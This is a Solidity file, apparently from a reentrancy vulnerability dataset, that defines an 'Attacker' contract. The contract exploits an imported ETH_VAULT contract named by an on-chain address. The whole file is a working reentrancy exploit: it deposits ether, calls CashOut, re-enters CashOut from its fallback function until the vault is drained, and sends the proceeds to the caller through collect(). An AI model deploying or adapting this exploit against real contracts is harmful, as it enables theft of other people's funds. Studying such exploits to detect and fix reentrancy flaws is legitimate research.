pragma solidity ^0.4.24;

import "../dataset/reentrancy/0xbaf51e761510c1a11bf48dd87c0307ac8a8c8a4f.sol";

contract Attacker {
    ETH_VAULT public vault;
    uint public amount;

    function Attacker(address _vault) public payable {
        vault = ETH_VAULT(_vault);
    }

    function attack() public payable {
        amount = msg.value;
        vault.Deposit.value(msg.value)();
        vault.CashOut(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function () public payable {
        if (address(vault).balance >= amount) {
            vault.CashOut(amount);
        }
    }
}
